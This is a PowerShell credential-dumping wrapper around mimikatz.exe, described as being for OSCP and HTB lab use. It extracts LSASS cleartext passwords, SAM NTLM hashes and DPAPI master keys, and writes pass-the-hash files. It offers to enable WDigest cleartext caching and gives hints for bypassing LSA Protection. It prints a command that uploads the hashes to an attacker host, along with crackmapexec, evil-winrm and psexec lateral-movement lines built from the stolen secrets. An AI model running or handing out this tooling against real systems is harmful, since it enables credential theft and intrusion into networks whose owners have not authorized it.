<#
    markkatz.ps1  --  credential-dumping wizard, clean output on top of real mimikatz.exe
    Windows sibling of markpeas-win / markprobe. Does NOT reimplement LSASS/SAM/DPAPI
    extraction -- it drives the real mimikatz.exe engine and reformats its output into
    readable per-user tables, so you get mimikatz's tested extraction with none of the
    raw wall-of-text.

        Authorized security testing / OSCP / HTB lab use only.

    Usage:
        powershell -ep bypass -f markkatz.ps1 -Wizard
        powershell -ep bypass -f markkatz.ps1 -Module all -MimikatzPath .\mimikatz.exe
        powershell -ep bypass -f markkatz.ps1 -Module lsass -Json out.json
        powershell -ep bypass -f markkatz.ps1 -Auto              # non-interactive, runs everything
        powershell -ep bypass -f markkatz.ps1 -Auto -Wordlist rockyou.txt   # also auto-crack via hashcat
        powershell -ep bypass -f markkatz.ps1 -Man                         # print the manual mimikatz commands, run nothing
#>

[CmdletBinding()]
param(
    [string]$MimikatzPath = "",
    [ValidateSet("lsass", "sam", "dpapi", "all")]
    [string]$Module = "",
    [switch]$Wizard,
    [switch]$Auto,
    [switch]$Man,
    [switch]$Exam,
    [switch]$NoColor,
    [switch]$SkipChecks,
    [string]$Json,
    [string]$HashFile,
    [string]$Wordlist,
    [string]$UploadUrl
)

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference    = "SilentlyContinue"

# ------------------------------------------------------------------ colour ----
function _c($t, $col) {
    if ($NoColor) { return $t }
    $map = @{ red=31; yel=33; grn=32; cyn=36; mag=35; wht=37; dim=90 }
    "$([char]27)[1;$($map[$col])m$t$([char]27)[0m"
}
function RED($t){_c $t 'red'}; function YEL($t){_c $t 'yel'}; function GRN($t){_c $t 'grn'}
function CYN($t){_c $t 'cyn'}; function MAG($t){_c $t 'mag'}; function DIM($t){_c $t 'dim'}
function Section($t) {
    Write-Host ""
    Write-Host (CYN ("== " + $t + " " + ("=" * [Math]::Max(2, 60 - $t.Length))))
}

# stdin is a terminal only when running interactively AND not forced with -Auto
$Interactive = (-not $Auto) -and ([Environment]::UserInteractive) -and (-not [Console]::IsInputRedirected)

# =============================================================== PRECHECKS ====
Write-Host (MAG "  ==== markkatz :: credential-dump wizard (mimikatz engine) ====")

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).`
    IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
Write-Host "  user: $env:USERDOMAIN\$env:USERNAME   elevated: $isAdmin"
if (-not $isAdmin) {
    Write-Host (YEL "  [!] Not running elevated -- sekurlsa/lsadump need SeDebugPrivilege as local admin.")
    Write-Host (DIM "      Re-launch from an elevated prompt: Start-Process powershell -Verb runAs")
}

# Locate mimikatz.exe: explicit path -> same dir as this script -> PATH ->
# common OSCP/HTB Academy tool-drop locations (x64 preferred over Win32, since
# a 32-bit mimikatz can't read a 64-bit lsass.exe) -> bounded recursive search
# under C:\Tools. Auto-discovery is always printed, never silent.
if (-not $MimikatzPath) {
    $here = Join-Path (Split-Path -Parent $MyInvocation.MyCommand.Path) "mimikatz.exe"
    if (Test-Path $here) {
        $MimikatzPath = $here
    } else {
        $onPath = Get-Command mimikatz.exe -ErrorAction SilentlyContinue
        if ($onPath) { $MimikatzPath = $onPath.Source }
    }
    if (-not $MimikatzPath) {
        $commonPaths = @(
            "C:\Tools\mimikatz\x64\mimikatz.exe",
            "C:\Tools\mimikatz\mimikatz.exe",
            "C:\Tools\mimikatz\Win32\mimikatz.exe",
            "$env:USERPROFILE\Desktop\mimikatz.exe",
            "$env:USERPROFILE\Downloads\mimikatz.exe"
        )
        foreach ($p in $commonPaths) {
            if (Test-Path $p) { $MimikatzPath = $p; break }
        }
    }
    if (-not $MimikatzPath -and (Test-Path "C:\Tools")) {
        Write-Host (DIM "  mimikatz.exe not in the usual spots -- searching C:\Tools (bounded depth)...")
        $candidates = Get-ChildItem -Path "C:\Tools" -Filter "mimikatz.exe" -Recurse -Depth 3 -ErrorAction SilentlyContinue
        $found = $candidates | Where-Object { $_.FullName -match '\\x64\\' } | Select-Object -First 1
        if (-not $found) { $found = $candidates | Select-Object -First 1 }
        if ($found) { $MimikatzPath = $found.FullName }
    }
    if ($MimikatzPath) { Write-Host (DIM "  auto-discovered: $MimikatzPath") }
}
if ((-not $MimikatzPath -or -not (Test-Path $MimikatzPath)) -and $Interactive) {
    Write-Host (YEL "  [!] mimikatz.exe not found anywhere searched (script dir, PATH, C:\Tools, Desktop, Downloads).")
    $typed = Read-Host "      Type the full path to mimikatz.exe (or leave blank to give up)"
    if ($typed -and (Test-Path $typed)) { $MimikatzPath = $typed }
}
if (-not $MimikatzPath -or -not (Test-Path $MimikatzPath)) {
    Write-Host (RED "  [x] mimikatz.exe not found.")
    Write-Host (DIM "      Pass -MimikatzPath <path> directly, or drop mimikatz.exe next to this script.")
    exit 1
}
Write-Host (DIM "  engine: $MimikatzPath")

# =============================================================== -Man MODE ====
# Print the literal mimikatz command and run nothing -- no registry reads,
# no privilege::debug, nothing touched. For exam documentation, learning the
# manual technique, or a machine where the wrapper itself won't run.
if ($Man) {
    $hashBase = if ($HashFile) { $HashFile } else { "markkatz_hashes.txt" }
    Section "Manual Playbook (copy/paste -- nothing has been run)"
    Write-Host ""
    Write-Host (CYN "-- Credential dumping -- needs local admin, run FROM an elevated prompt --")
    Write-Host "  $MimikatzPath `"privilege::debug`" `"sekurlsa::logonpasswords`" `"lsadump::sam`" `"sekurlsa::dpapi`" `"exit`""
    Write-Host (DIM "  'Access is denied' / RtlAdjustPrivilege errors mean you are not local admin yet.")
    Write-Host ""
    Write-Host (CYN "-- Transfer any NTLM hashes off-target, hashcat is almost never on a Windows box --")
    if ($UploadUrl) {
        Write-Host "  iwr -Method Put -InFile $hashBase -Uri $UploadUrl/$hashBase"
    } else {
        Write-Host "  iwr -Method Put -InFile $hashBase -Uri http://<kali-ip>:8000/upload/$hashBase"
    }
    Write-Host ""
    Write-Host (CYN "-- Crack on your attacker box --")
    Write-Host "  hashcat -m 1000 $hashBase /usr/share/wordlists/rockyou.txt --potfile-path katz.pot --quiet"
    Write-Host ""
    Write-Host (DIM "  markkatz -Man done. Nothing was executed.")
    exit 0
}

# ============================================================== ENV CHECKS ====
# These three catch the failure modes that otherwise look identical to "no
# creds cached" -- worth a look before spending a run on a host that can't
# give sekurlsa anything back.
if (-not $SkipChecks) {
    Section "Environment Checks"

    $lsaPPL = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name RunAsPPL -ErrorAction SilentlyContinue).RunAsPPL
    if ($lsaPPL -eq 1) {
        Write-Host (RED "  [!] LSA Protection (RunAsPPL) is ENABLED -- sekurlsa will fail to open lsass.exe.")
        Write-Host (DIM "      Bypass needs mimikatz's signed driver: 'privilege::debug' then '!+' then '!processprotect /process:lsass.exe /remove'")
        Write-Host (DIM "      Or dump offline: rundll32 comsvcs.dll, MiniDump <lsass pid> lsass.dmp full  -> parse with pypykatz/mimikatz minidump")
    } else {
        Write-Host (GRN "  [ok] LSA Protection (RunAsPPL) not enabled.")
    }

    $lsaCfgFlags = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\LSA" -Name LsaCfgFlags -ErrorAction SilentlyContinue).LsaCfgFlags
    $dgVBS = $null
    try { $dgVBS = (Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard -ClassName Win32_DeviceGuard -ErrorAction Stop).SecurityServicesRunning } catch {}
    if ($lsaCfgFlags -in @(1, 2) -or ($dgVBS -contains 1)) {
        Write-Host (RED "  [!] Credential Guard appears ENABLED -- LSASS secrets live in an isolated VBS container; sekurlsa cannot read them.")
        Write-Host (DIM "      No mimikatz bypass exists for this. Look elsewhere: DPAPI blobs, files/registry, Kerberos tickets (Rubeus), NTLM relay.")
    } else {
        Write-Host (GRN "  [ok] Credential Guard not detected.")
    }

    $wdigest = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest" -Name UseLogonCredential -ErrorAction SilentlyContinue).UseLogonCredential
    if ($wdigest -eq 1) {
        Write-Host (GRN "  [ok] WDigest UseLogonCredential=1 -- cleartext passwords will be cached for logons going forward.")
    } else {
        Write-Host (YEL "  [i] WDigest UseLogonCredential is off (default since Win10/2012R2) -- cleartext won't show up unless another provider caches it.")
        if ($isAdmin -and $Interactive) {
            $flip = Read-Host "      Enable it now for future logons? Needs a fresh logon to take effect, not retroactive [y/N]"
            if ($flip -match '^[Yy]') {
                Set-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest" -Name UseLogonCredential -Value 1 -Type DWord
                Write-Host (DIM "      Set. Trigger or wait for a re-logon, then re-run markkatz -Module lsass.")
            }
        }
    }
}

# =================================================================== WIZARD ====
if ($Wizard -or (-not $Module -and $Interactive)) {
    Write-Host ""
    Write-Host "  What do you want to pull?"
    Write-Host "    [1] LSASS logon creds  (sekurlsa::logonpasswords -- live sessions, cleartext if WDigest/SSP cached)"
    Write-Host "    [2] Local SAM hashes    (lsadump::sam -- needs local admin token)"
    Write-Host "    [3] DPAPI master keys   (sekurlsa::dpapi -- unlocks saved browser/wifi/RDP creds)"
    Write-Host "    [4] All of the above"
    $choice = Read-Host "  Choice [4]"
    $Module = switch ($choice) {
        "1" { "lsass" }; "2" { "sam" }; "3" { "dpapi" }; default { "all" }
    }
} elseif (-not $Module) {
    $Module = "all"
}

# ============================================================= RUN MIMIKATZ ====
$cmds = New-Object System.Collections.Generic.List[string]
$cmds.Add("privilege::debug")
if ($Module -in @("lsass", "all")) { $cmds.Add("sekurlsa::logonpasswords") }
if ($Module -in @("sam", "all"))   { $cmds.Add("lsadump::sam") }
if ($Module -in @("dpapi", "all")) { $cmds.Add("sekurlsa::dpapi") }
$cmds.Add("exit")

Section "Running mimikatz ($Module)"
Write-Host (DIM "  $($cmds -join ' | ')")
$mkArgs = $cmds | ForEach-Object { "`"$_`"" }
$raw = & $MimikatzPath $mkArgs 2>$null | Out-String
if (-not $raw) {
    Write-Host (RED "  [x] mimikatz produced no output -- check the path/architecture (x86 vs x64) and elevation.")
    exit 1
}

# ================================================================== PARSING ====
function Get-Field($block, $name) {
    $m = [regex]::Match($block, "$name\s*[:=]\s*(.+)")
    if ($m.Success) { return $m.Groups[1].Value.Trim() }
    return $null
}

# Scope each parser to its own command's output only. mimikatz commands other
# than sekurlsa::logonpasswords -- notably sekurlsa::dpapi -- ALSO print an
# "Authentication Id :" header per session, so parsing lsass creds from the
# whole raw blob picks up phantom empty entries from those sections too.
function Get-Section($raw, $cmd) {
    $m = [regex]::Match($raw, "(?s)mimikatz\(commandline\)\s*#\s*$([regex]::Escape($cmd))\s*(.*?)(?=mimikatz\(commandline\)\s*#|\z)")
    if ($m.Success) { return $m.Groups[1].Value }
    return $raw   # fallback: unrecognised banner format, parse everything
}

$results = [ordered]@{ lsass = @(); sam = @(); dpapi = @() }

# --- sekurlsa::logonpasswords: split on each "Authentication Id :" block ------
if ($Module -in @("lsass", "all")) {
    $lsassRaw = Get-Section $raw "sekurlsa::logonpasswords"
    $blocks = [regex]::Split($lsassRaw, "(?=Authentication Id\s*:)")
    foreach ($b in $blocks) {
        if ($b -notmatch "Authentication Id\s*:") { continue }
        $user = Get-Field $b "User Name"
        $dom  = Get-Field $b "Domain"
        if (-not $user -or $user -in @("(null)", "")) { continue }
        if ($user -match "^(DWM-|UMFD-)") { continue }   # noise: window-manager / font-driver sessions

        $ntlm = [regex]::Match($b, "\*\s*NTLM\s*:\s*([0-9a-fA-F]{32})")
        $sha1 = [regex]::Match($b, "\*\s*SHA1\s*:\s*([0-9a-fA-F]{40})")
        $passMatches = [regex]::Matches($b, "\*\s*Password\s*:\s*(.+)") |
            Where-Object { $_.Groups[1].Value.Trim() -notin @("", "(null)") }
        $cleartext = if ($passMatches.Count -gt 0) { $passMatches[0].Groups[1].Value.Trim() } else { $null }

        $results.lsass += [pscustomobject]@{
            User = $user; Domain = $dom
            NTLM = $(if ($ntlm.Success) { $ntlm.Groups[1].Value } else { $null })
            SHA1 = $(if ($sha1.Success) { $sha1.Groups[1].Value } else { $null })
            Cleartext = $cleartext
        }
    }
    # de-dupe: same user/domain shows up once per logon session
    $results.lsass = $results.lsass | Sort-Object User, Domain, NTLM, Cleartext -Unique
}

# --- lsadump::sam: RID / User / Hash NTLM lines -------------------------------
if ($Module -in @("sam", "all")) {
    $samRaw = Get-Section $raw "lsadump::sam"
    $samMatches = [regex]::Matches($samRaw, "RID\s*:\s*\S+\s*\((\d+)\)\s*[\r\n]+User\s*:\s*(\S+)[\s\S]*?Hash NTLM\s*:\s*([0-9a-fA-F]{32})")
    foreach ($m in $samMatches) {
        $results.sam += [pscustomobject]@{
            RID = $m.Groups[1].Value; User = $m.Groups[2].Value; NTLM = $m.Groups[3].Value
        }
    }
}

# --- sekurlsa::dpapi: per-masterkey GUID + sha1(key) --------------------------
if ($Module -in @("dpapi", "all")) {
    $dpapiRaw = Get-Section $raw "sekurlsa::dpapi"
    $dpMatches = [regex]::Matches($dpapiRaw, "(?i)\*?\s*GUID\s*:\s*\{?([0-9a-fA-F-]{36})\}?[\s\S]*?\*?\s*sha1\(key\)\s*:\s*([0-9a-fA-F]{40})")
    foreach ($m in $dpMatches) {
        $results.dpapi += [pscustomobject]@{ GUID = $m.Groups[1].Value; Sha1Key = $m.Groups[2].Value }
    }
    $results.dpapi = $results.dpapi | Sort-Object GUID, Sha1Key -Unique
}

# ================================================================== OUTPUT =====
$totalHits = $results.lsass.Count + $results.sam.Count + $results.dpapi.Count

if ($results.lsass.Count -gt 0) {
    Section "LSASS Logon Credentials"
    foreach ($r in $results.lsass) {
        $who = GRN "$($r.Domain)\$($r.User)"
        Write-Host "  $who"
        if ($r.Cleartext) { Write-Host "    $(RED 'cleartext') : $($r.Cleartext)" }
        if ($r.NTLM)      { Write-Host "    ntlm      : $($r.NTLM)" }
        if ($r.SHA1 -and -not $Exam) { Write-Host "    $(DIM "sha1      : $($r.SHA1)")" }
        if (-not $r.Cleartext -and -not $r.NTLM) { Write-Host "    $(DIM '(no usable secret in this session)')" }
    }
} elseif ($Module -in @("lsass", "all")) {
    Write-Host (DIM "  No LSASS credentials recovered (no cached logons, or not elevated/SeDebug).")
}

if ($results.sam.Count -gt 0) {
    Section "Local SAM Hashes"
    foreach ($r in $results.sam) {
        Write-Host "  $(GRN $r.User)  (RID $($r.RID))"
        Write-Host "    ntlm      : $($r.NTLM)"
        Write-Host "    $(DIM "crack     : hashcat -m 1000 $($r.NTLM) rockyou.txt")"
    }
} elseif ($Module -in @("sam", "all")) {
    Write-Host (DIM "  No SAM hashes recovered (needs local Administrator token).")
}

if ($results.dpapi.Count -gt 0) {
    Section "DPAPI Master Keys"
    foreach ($r in $results.dpapi) {
        Write-Host "  guid: $($r.GUID)"
        Write-Host "    sha1(key) : $($r.Sha1Key)"
        Write-Host "    $(DIM "next: dpapi::cred /in:<blob> /masterkey:<key>  (decrypt saved browser/wifi/RDP creds)")"
    }
} elseif ($Module -in @("dpapi", "all")) {
    Write-Host (DIM "  No DPAPI master keys recovered from memory.")
}

$clear = $results.lsass | Where-Object Cleartext
$ntlmCreds = @($results.lsass | Where-Object NTLM) + @($results.sam | ForEach-Object { [pscustomobject]@{ User=$_.User; Domain=$env:COMPUTERNAME; NTLM=$_.NTLM } })
$ntlmCreds = $ntlmCreds | Sort-Object User, Domain, NTLM -Unique

# --------------------------------------------------------- hash file export ---
$cracked = @{}
if ($ntlmCreds.Count -gt 0) {
    if (-not $HashFile) { $HashFile = "markkatz_hashes.txt" }
    $ntlmCreds | ForEach-Object { "$($_.User):$($_.NTLM)" } | Sort-Object -Unique | Out-File -Encoding ascii $HashFile
    Write-Host (DIM "  wrote $($ntlmCreds.Count) NTLM hash(es) -> $HashFile  (hashcat -m 1000 $HashFile <wordlist>)")

    $pthFile = [IO.Path]::ChangeExtension($HashFile, ".pth.txt")
    $ntlmCreds | ForEach-Object { $_.NTLM } | Sort-Object -Unique | Out-File -Encoding ascii $pthFile
    Write-Host (DIM "  wrote pass-the-hash list -> $pthFile")

    # ------------------------------------------------------- hashcat auto-crack -
    # hashcat is almost never installed on a Windows target -- check regardless
    # of -Wordlist so we can point you at transferring the file off-target
    # instead of leaving that as a manual step to work out afterward.
    $hashcatExe = (Get-Command hashcat.exe -ErrorAction SilentlyContinue).Source
    $crackedLocally = $false
    if ($Wordlist -and $hashcatExe) {
        if (-not (Test-Path $Wordlist)) {
            Write-Host (YEL "  [i] -Wordlist path not found ($Wordlist) -- skipping auto-crack.")
        } else {
            Write-Host (DIM "  running hashcat -m 1000 against $pthFile ...")
            $potfile = [IO.Path]::ChangeExtension($HashFile, ".pot")
            & $hashcatExe -m 1000 $pthFile $Wordlist --potfile-path $potfile --quiet 2>$null | Out-Null
            if (Test-Path $potfile) {
                Get-Content $potfile | ForEach-Object {
                    $parts = $_ -split ':', 2
                    if ($parts.Count -eq 2) { $cracked[$parts[0].ToLower()] = $parts[1] }
                }
            }
            Write-Host (DIM "  hashcat done -- $($cracked.Count)/$($ntlmCreds.Count) hash(es) cracked.")
            $crackedLocally = $true
        }
    }

    if (-not $crackedLocally) {
        Write-Host ""
        if (-not $hashcatExe) {
            Write-Host (YEL "  [i] hashcat.exe isn't on this machine (expected -- targets rarely have it). Crack on your attacker box instead:")
        } else {
            Write-Host (YEL "  [i] No -Wordlist given -- pass one to crack here, or crack on your attacker box:")
        }
        if ($UploadUrl) {
            Write-Host "    $(DIM "-> iwr -Method Put -InFile $HashFile -Uri $UploadUrl/$HashFile")"
        } else {
            Write-Host "    $(DIM "-> copy $HashFile off-target (e.g. markserve upload), then: hashcat -m 1000 $HashFile <wordlist>")"
        }
    }
}

if ($Json) {
    $results | ConvertTo-Json -Depth 4 | Out-File -Encoding utf8 $Json
    Write-Host (DIM "  wrote $Json")
}

Section "Summary - Ranked Next Steps"
Write-Host "  $totalHits credential item(s) recovered across $Module."
if ($totalHits -eq 0) {
    Write-Host (DIM "  Raw mimikatz output follows in case parsing missed a non-standard format:")
    Write-Host (DIM ($raw -split "`n" | Select-Object -First 30 | Out-String))
} else {
    if ($clear) {
        Write-Host (RED "  HIGH-VALUE -- cleartext password(s):")
        foreach ($r in $clear) {
            Write-Host "    * $($r.Domain)\$($r.User) : $($r.Cleartext)"
            Write-Host "      $(DIM "-> crackmapexec smb <targets> -u $($r.User) -p '$($r.Cleartext)'")"
            Write-Host "      $(DIM "-> evil-winrm -i <target> -u $($r.User) -p '$($r.Cleartext)'")"
        }
    }
    if ($ntlmCreds) {
        Write-Host (YEL "  Pass-the-hash candidates:")
        foreach ($r in $ntlmCreds) {
            $crackedPw = $cracked[$r.NTLM.ToLower()]
            Write-Host "    * $($r.Domain)\$($r.User) : $($r.NTLM)$(if ($crackedPw) { "  $(GRN "cracked -> $crackedPw")" })"
            if ($crackedPw) {
                Write-Host "      $(DIM "-> crackmapexec smb <targets> -u $($r.User) -p '$crackedPw'")"
            } else {
                Write-Host "      $(DIM "-> crackmapexec smb <targets> -u $($r.User) -H $($r.NTLM)")"
                Write-Host "      $(DIM "-> impacket-psexec -hashes :$($r.NTLM) $($r.Domain)/$($r.User)@<target>")"
            }
        }
    }
    if ($results.dpapi) {
        Write-Host (CYN "  DPAPI keys recovered -- decrypt saved app secrets:")
        Write-Host "    $(DIM 'Chrome/Edge/Wifi/RDP creds decrypt with the matching GUID + master key above.')"
    }
    if (-not $clear -and -not $ntlmCreds -and -not $results.dpapi) {
        Write-Host (DIM "  Nothing directly reusable yet -- try elevating first (SeDebug/local admin) and re-run.")
    }
}

Write-Host ""
Write-Host (DIM "  markkatz done. Loot every cleartext/NTLM before you move laterally.")
